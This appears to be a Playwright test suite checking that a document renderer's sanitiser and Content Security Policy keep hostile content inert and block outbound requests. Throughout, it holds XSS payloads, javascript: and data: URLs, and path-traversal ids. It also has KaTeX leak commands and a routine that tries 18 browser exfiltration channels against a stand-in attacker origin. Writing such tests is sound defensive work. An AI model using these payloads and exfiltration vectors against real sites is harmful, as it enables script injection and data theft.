// Safe canonical-AST rendering and the browser's outbound-request boundary
// (docs/SECURITY.md §4.3.1 and §4.3.3). Hostile content is rendered by the reference renderer
// under the enforced CSP; the tests assert inert DOM, no script execution, no CSP violation and no
// request to a third-party origin. A second loopback origin plays the attacker's server.
import type { APIRequestContext, Page } from '@playwright/test';

import type { DocumentNode } from '../../content/src/index.ts';
import { computed, expect, openVariant, test } from './fixtures.ts';

const PORT = Number(process.env['EVIDENCE_PORT'] ?? 4173);
const PROVIDER = `http://localhost:${String(PORT + 1)}`; // allow-listed in frame-src
const ATTACKER = `http://localhost:${String(PORT + 2)}`; // not allow-listed anywhere
const ID = '0190a8c4-5e2b-7c3d-8a1f-ed1000000001';

function doc(...children: unknown[]): DocumentNode {
  return { type: 'document', dialect_version: '1.0', profile: 'body', children } as DocumentNode;
}
const text = (value: string) => ({ type: 'text', value });
const paragraph = (...children: unknown[]) => ({ type: 'paragraph', children });

/** Paths (below the tag) that reached a stand-in origin; see `provider` in server.ts. */
async function paths(request: APIRequestContext, origin: string, tag: string): Promise<string[]> {
  const response = await request.get(`${origin}/__paths?tag=${encodeURIComponent(tag)}`);
  return (await response.json()) as string[];
}

async function render(page: Page, ast: DocumentNode) {
  await page.evaluate((value) => {
    (window as unknown as { renderAst: (a: unknown) => void }).renderAst(value);
  }, ast);
}

test.describe('hostile content renders inert', () => {
  test('text, links, ids, code and media attributes', async ({ page, evidence }) => {
    await openVariant(page, 'nonce');
    await render(
      page,
      doc(
        paragraph(
          text('<img src=x onerror="window.pwned_a=1"><script>window.pwned_b=1</script>'),
          { type: 'link', url: 'javascript:window.pwned_c=1', children: [text('js')] },
          { type: 'link', url: 'JaVaScRiPt:window.pwned_c=2', children: [text('mixed case')] },
          { type: 'link', url: 'java\nscript:window.pwned_c=3', children: [text('newline')] },
          {
            type: 'link',
            url: 'data:text/html,<script>window.pwned_c=4</script>',
            children: [text('data')],
          },
          { type: 'link', url: 'vbscript:x', children: [text('vb')] },
          {
            type: 'link',
            url: 'https://example.org/?q="onmouseover="window.pwned_c=5',
            children: [text('ok')],
          },
          { type: 'link', url: 'mailto:me@example.org', children: [text('mail')] },
          {
            type: 'internal_link',
            target: { kind: 'article', id: '"><img src=x onerror=window.pwned_d=1>' },
            children: [text('bad id')],
          },
          {
            type: 'internal_link',
            target: { kind: 'article', id: ID },
            children: [text('good id')],
          },
        ),
        { type: 'code_block', lang: '"><img src=x onerror=window.pwned_e=1>', value: '<b>raw</b>' },
        { type: 'code_block', lang: 'ts', value: '<b>raw</b>' },
        {
          type: 'image',
          media_id: ID,
          alt: '"><svg onload=window.pwned_f=1>',
          decorative: false,
          caption: [text('<i>caption</i>')],
          attribution: '<u>by</u>',
          licence: null,
        },
        {
          type: 'image',
          media_id: '../../api/v1/admin?x=',
          alt: 'x',
          decorative: false,
          caption: [],
          attribution: null,
          licence: null,
        },
        { type: 'callout', kind: 'note drop visually-hidden', title: [text('t')], children: [] },
        {
          type: 'citation_block',
          id: ID,
          kind: 'quote',
          stance: 'supports',
          sources: [],
          passage: '<script>window.pwned_g=1</script>',
          note: '<b>note</b>',
          target: { type: 'section' },
          anchor: { start: 0, end: 1 },
        },
      ),
    );
    const preview = page.locator('#preview');
    // inert: everything hostile is plain text
    await expect(preview).toContainText('<img src=x onerror="window.pwned_a=1">');
    await expect(preview).toContainText('<script>window.pwned_g=1</script>');
    expect(await preview.locator('script, style, iframe, object, embed, svg, form').count()).toBe(
      0,
    );
    const attributes = await preview.evaluate((root) => {
      const bad: string[] = [];
      for (const element of root.querySelectorAll('*')) {
        for (const name of element.getAttributeNames()) {
          if (name.startsWith('on') || name === 'style' || name === 'srcdoc') bad.push(name);
        }
      }
      return bad;
    });
    expect(attributes).toEqual([]);
    // only the two good links exist; every other scheme lost its anchor
    const hrefs = await preview
      .locator('a')
      .evaluateAll((anchors) =>
        anchors.map((a) => [
          a.getAttribute('href'),
          a.getAttribute('rel'),
          a.getAttribute('target'),
        ]),
      );
    expect(hrefs).toEqual([
      [
        'https://example.org/?q=%22onmouseover=%22window.pwned_c=5',
        'noopener noreferrer',
        '_blank',
      ],
      ['mailto:me@example.org', 'noopener noreferrer', '_blank'],
      [`#/article/${ID}`, null, null],
    ]);
    // the hostile code language is not a class; the good one is
    expect(
      await preview
        .locator('code[class]')
        .evaluateAll((e) => e.map((c) => c.getAttribute('class'))),
    ).toEqual(['language-ts']);
    // media: the valid id loads from the media route, the path-traversal id never becomes a URL
    expect(
      await preview.locator('img').evaluateAll((e) => e.map((i) => i.getAttribute('src'))),
    ).toEqual([`/media/${ID}`]);
    await expect(preview).toContainText('Image unavailable');
    // a refused internal link keeps its label (§4.3.1 item 3)
    await expect(preview.locator('span.link-refused', { hasText: 'bad id' })).toHaveCount(1);
    expect(await preview.locator('aside').getAttribute('class')).toBe('callout callout-note');
    const pwned = await page.evaluate(() =>
      Object.keys(window).filter((key) => key.startsWith('pwned_')),
    );
    expect(pwned).toEqual([]);
    expect(await evidence.violations()).toEqual([]);
  });

  test('enumerations and text attributes: hostile kind, stance, link kind, alt and title', async ({
    page,
    evidence,
  }) => {
    await openVariant(page, 'nonce');
    const hostile = '"><img src=x onerror=window.pwned_k=1>';
    const citation = (kind: string, stance: string) => ({
      type: 'citation_block',
      id: ID,
      kind,
      stance,
      sources: [],
      passage: `passage ${kind}`,
      note: null,
      target: { type: 'section' },
      anchor: { start: 0, end: 1 },
    });
    await render(
      page,
      doc(
        paragraph(
          // a hostile link kind never reaches the href; the label stays
          {
            type: 'internal_link',
            target: { kind: `article/../../api?x=${hostile}`, id: ID },
            children: [text('bad kind')],
          },
          {
            type: 'internal_link',
            target: { kind: 'section', id: ID },
            children: [text('good kind')],
          },
          // a refused link may carry formatted children; they stay, as plain DOM
          {
            type: 'internal_link',
            target: { kind: 'article', id: 'not-a-uuid' },
            children: [{ type: 'strong', children: [text('strong label')] }],
          },
        ),
        citation('quote', 'supports'),
        citation(hostile, 'supports'),
        citation('quote', `${hostile} contradicts`),
        {
          type: 'image',
          media_id: ID,
          alt: hostile,
          decorative: false,
          caption: [],
          attribution: null,
          licence: null,
        },
        {
          type: 'audio',
          media_id: ID,
          title: hostile,
          caption: [],
        },
      ),
    );
    const preview = page.locator('#preview');
    const links = await preview
      .locator('a')
      .evaluateAll((anchors) => anchors.map((a) => a.getAttribute('href')));
    expect(links).toEqual([`#/section/${ID}`]);
    await expect(preview.locator('span.link-refused')).toHaveCount(2);
    await expect(preview.locator('span.link-refused', { hasText: 'bad kind' })).toHaveCount(1);
    await expect(
      preview.locator('span.link-refused strong', { hasText: 'strong label' }),
    ).toHaveCount(1);
    // the good citation carries its enumerations, the hostile ones carry no data-* value
    const citations = await preview
      .locator('.citation')
      .evaluateAll((nodes) =>
        nodes.map((n) => [n.getAttribute('data-kind'), n.getAttribute('data-stance')]),
      );
    expect(citations).toEqual([
      ['quote', 'supports'],
      [null, 'supports'],
      ['quote', null],
    ]);
    // free text stays text in the two text attributes and in nothing else
    expect(await preview.locator('img').getAttribute('alt')).toBe(hostile);
    expect(await preview.locator('audio').getAttribute('title')).toBe(hostile);
    const names = await preview.evaluate((root) => {
      const bad: string[] = [];
      for (const element of root.querySelectorAll('*')) {
        for (const name of element.getAttributeNames()) {
          if (name.startsWith('on') || name === 'style' || name === 'srcdoc') bad.push(name);
        }
      }
      return bad;
    });
    expect(names).toEqual([]);
    expect(await preview.locator('img[src="x"], img[onerror]').count()).toBe(0);
    const pwned = await page.evaluate(() =>
      Object.keys(window).filter((key) => key.startsWith('pwned_')),
    );
    expect(pwned).toEqual([]);
    expect(await evidence.violations()).toEqual([]);
  });

  test('math: KaTeX stays non-trusting, bounded, and styled through the CSSOM only', async ({
    page,
    evidence,
    request,
  }, testInfo) => {
    await openVariant(page, 'nonce');
    const tag = `math-${testInfo.project.name}-${String(Date.now())}`;
    const hostile = [
      String.raw`\href{javascript:window.pwned_h=1}{click}`,
      String.raw`\url{${ATTACKER}/${tag}/leak}`,
      String.raw`\includegraphics{${ATTACKER}/${tag}/leak.png}`,
      String.raw`\htmlStyle{background:url(${ATTACKER}/${tag}/leak)}{x}`,
      String.raw`\htmlClass{visually-hidden}{x}`,
      String.raw`\htmlId{evil}{x}`,
      String.raw`\htmlData{evil=1}{x}`,
      String.raw`\def\a{\a\a}\a`,
      String.raw`\rule{9999em}{9999em}`,
      String.raw`\input{/etc/passwd}`,
      String.raw`\text{<img src=x onerror=window.pwned_i=1>}`,
    ];
    await render(
      page,
      doc(
        ...hostile.map((tex) => ({ type: 'math_block', tex })),
        paragraph({
          type: 'math_inline',
          tex: String.raw`\color{red}{x} + \frac{a}{b} + \sqrt{2}`,
        }),
      ),
    );
    const math = page.locator('#preview .math');
    await expect(math).toHaveCount(hostile.length + 1);
    // \html*, the macro bomb, \input and the markup-looking \text fell back to their source as
    // code; \href, \url and \includegraphics are shown as the unsupported command, never linked
    expect(await page.locator('#preview .math-fallback').count()).toBeGreaterThanOrEqual(6);
    expect(
      await page.locator('#preview').evaluate((root) => ({
        anchors: root.querySelectorAll('a').length,
        images: root.querySelectorAll('img').length,
        stylesWithUrl: [...root.querySelectorAll('[style]')].filter((e) =>
          (e.getAttribute('style') ?? '').includes('url('),
        ).length,
        evilClass: root.querySelectorAll('.visually-hidden, #evil, [data-evil]').length,
      })),
    ).toEqual({ anchors: 0, images: 0, stylesWithUrl: 0, evilClass: 0 });
    await expect(page.locator('#preview .katex-html').last()).toBeVisible();
    // positive control: \color works, set through the CSSOM, so it is not a style-src violation
    const colored = await page
      .locator('#preview .katex-html span')
      .evaluateAll((spans) =>
        spans.some(
          (s) =>
            (s as HTMLElement).style.color === 'red' &&
            getComputedStyle(s).color === 'rgb(255, 0, 0)',
        ),
      );
    expect(colored).toBe(true);
    // layout struts get their heights from the CSSOM as well
    expect(
      await page
        .locator('#preview .katex-html .katex-strut')
        .last()
        .evaluate((e) => getComputedStyle(e).height),
    ).not.toBe('0px');
    expect(
      await page.evaluate(() => Object.keys(window).filter((k) => k.startsWith('pwned_'))),
    ).toEqual([]);
    expect(await evidence.violations()).toEqual([]);
    expect(await paths(request, ATTACKER, tag)).toEqual([]);
  });

  test('the forbidden path, renderToString + innerHTML, is refused by the policy', async ({
    page,
    evidence,
  }) => {
    await openVariant(page, 'nonce');
    await page.evaluate(() => {
      (window as unknown as { innerHtmlProbe: (tex: string) => void }).innerHtmlProbe(
        'x^2 + \\frac{a}{b}',
      );
    });
    // violation events are queued tasks: wait for them instead of reading right after the script
    await expect
      .poll(async () =>
        (await evidence.violations()).some((v) => v.directive.startsWith('style-src')),
      )
      .toBe(true);
    const strut = await computed(page, '#preview > div:last-child .katex-html .katex-strut', [
      'height',
    ]);
    expect(strut['height']).toBe('0px'); // the heights never arrived: KaTeX markup is broken
  });
});

test.describe('video is click-to-load and provider-allow-listed', () => {
  test('no provider request before the click; sandboxed iframe after; others never load', async ({
    page,
    evidence,
    request,
  }, testInfo) => {
    await openVariant(page, 'nonce');
    const tag = `video-${testInfo.project.name}-${String(Date.now())}`;
    await render(
      page,
      doc(
        {
          type: 'video',
          media_id: null,
          url: `${PROVIDER}/${tag}/embed`,
          title: 'Allowed',
          caption: [],
        },
        {
          type: 'video',
          media_id: null,
          url: `${ATTACKER}/${tag}/embed`,
          title: 'Not allowed',
          caption: [],
        },
        { type: 'video', media_id: null, url: 'not a url', title: 'Broken', caption: [] },
        {
          type: 'video',
          media_id: null,
          url: 'javascript:window.pwned_j=1',
          title: 'Script',
          caption: [],
        },
        { type: 'video', media_id: '../etc', url: null, title: 'Bad id', caption: [] },
      ),
    );
    await page.waitForTimeout(500);
    expect(await paths(request, PROVIDER, tag)).toEqual([]);
    expect(evidence.requests.filter((u) => u.startsWith(PROVIDER))).toEqual([]);
    expect(await page.locator('#preview iframe').count()).toBe(0);
    expect(await page.locator('#preview button:disabled').count()).toBe(3);

    await page.locator('#preview button.video-facade:not([disabled])').click();
    const frame = page.locator('#preview iframe');
    await expect(frame).toHaveCount(1);
    await expect.poll(() => paths(request, PROVIDER, tag)).toEqual(['/embed']);
    expect(await frame.getAttribute('sandbox')).toBe(
      'allow-scripts allow-same-origin allow-presentation',
    );
    expect(await frame.getAttribute('referrerpolicy')).toBe('no-referrer');
    expect(await paths(request, ATTACKER, tag)).toEqual([]);
    expect(await evidence.violations()).toEqual([]);
  });
});

/** Every browser-side way of contacting an origin that the page, once compromised, could try. */
async function attemptAllVectors(page: Page, target: string): Promise<string[]> {
  return page.evaluate(async (base) => {
    const attempted: string[] = [];
    const run = async (name: string, action: () => unknown) => {
      attempted.push(name);
      try {
        await action();
      } catch {
        // refused synchronously or asynchronously: either way it is recorded as attempted
      }
    };
    const add = (
      tag: string,
      props: Record<string, string>,
      parent: HTMLElement = document.body,
    ) => {
      const element = document.createElement(tag);
      for (const [key, value] of Object.entries(props)) element.setAttribute(key, value);
      parent.appendChild(element);
      return element;
    };
    await run('fetch', () => fetch(`${base}/fetch`));
    await run('xhr', () => {
      const x = new XMLHttpRequest();
      x.open('GET', `${base}/xhr`);
      x.send();
    });
    await run('beacon', () => navigator.sendBeacon(`${base}/beacon`, 'x'));
    await run('websocket', () => new WebSocket(`${base.replace('http', 'ws')}/websocket`));
    await run('eventsource', () => new EventSource(`${base}/eventsource`));
    await run('image', () => add('img', { src: `${base}/image` }));
    await run('script', () => add('script', { src: `${base}/script` }));
    await run('stylesheet', () =>
      add('link', { rel: 'stylesheet', href: `${base}/stylesheet` }, document.head),
    );
    await run('prefetch', () =>
      add('link', { rel: 'prefetch', href: `${base}/prefetch` }, document.head),
    );
    await run('iframe', () => add('iframe', { src: `${base}/iframe` }));
    await run('object', () => add('object', { data: `${base}/object` }));
    await run('embed', () => add('embed', { src: `${base}/embed` }));
    await run('video', () => add('video', { src: `${base}/video`, preload: 'auto' }));
    await run('audio', () => add('audio', { src: `${base}/audio`, preload: 'auto' }));
    await run('ping', () => {
      const a = add('a', { href: '#', ping: `${base}/ping` });
      a.click();
    });
    await run('form', () => {
      // submitted into a named frame so that the control page is not navigated away
      add('iframe', { name: 'sink' });
      const f = add('form', {
        action: `${base}/form`,
        method: 'post',
        target: 'sink',
      }) as HTMLFormElement;
      f.submit();
    });
    await run('base', () => add('base', { href: `${base}/base/` }, document.head));
    await run('module-import', () => import(/* @vite-ignore */ `${base}/module`));
    await new Promise((resolve) => setTimeout(resolve, 1500));
    return attempted;
  }, target);
}

test.describe('the browser cannot be made to call a third party (connect/img/frame/... directives)', () => {
  test('control: without a policy the same vectors do reach the unlisted origin', async ({
    page,
    request,
  }, testInfo) => {
    const tag = `control-${testInfo.project.name}-${String(Date.now())}`;
    await page.goto('/no-csp');
    const attempted = await attemptAllVectors(page, `${ATTACKER}/${tag}`);
    const reached = await paths(request, ATTACKER, tag);
    await testInfo.attach('vectors-reaching-the-origin-without-csp', {
      body: JSON.stringify({ attempted, reached }, null, 2),
      contentType: 'application/json',
    });
    // the vectors that every engine sends: if one of these stops arriving, the harness is broken
    for (const vector of [
      '/fetch',
      '/xhr',
      '/beacon',
      '/image',
      '/script',
      '/stylesheet',
      '/iframe',
    ]) {
      expect(reached, vector).toContain(vector);
    }
  });

  test('every outbound vector towards an unlisted origin is blocked and never reaches it', async ({
    page,
    evidence,
    request,
  }, testInfo) => {
    const tag = `enforced-${testInfo.project.name}-${String(Date.now())}`;
    await openVariant(page, 'nonce');
    const attempted = await attemptAllVectors(page, `${ATTACKER}/${tag}`);
    expect(attempted.length).toBe(18);
    expect(await paths(request, ATTACKER, tag)).toEqual([]);
    // where the engine reports the request at all (Chromium), it was refused before it was sent
    for (const url of evidence.requests.filter((u) => u.startsWith(ATTACKER))) {
      expect(evidence.failedRequests, url).toContain(url);
    }
    const directives = new Set(
      (await evidence.violations()).map((v) => v.directive.replace(/-(elem|attr)$/, '')),
    );
    for (const expected of [
      'connect-src',
      'img-src',
      'script-src',
      'style-src',
      'frame-src',
      'object-src',
      'media-src',
      'form-action',
      'base-uri',
    ]) {
      expect(directives.has(expected), `${expected} in ${[...directives].join(', ')}`).toBe(true);
    }
  });
});
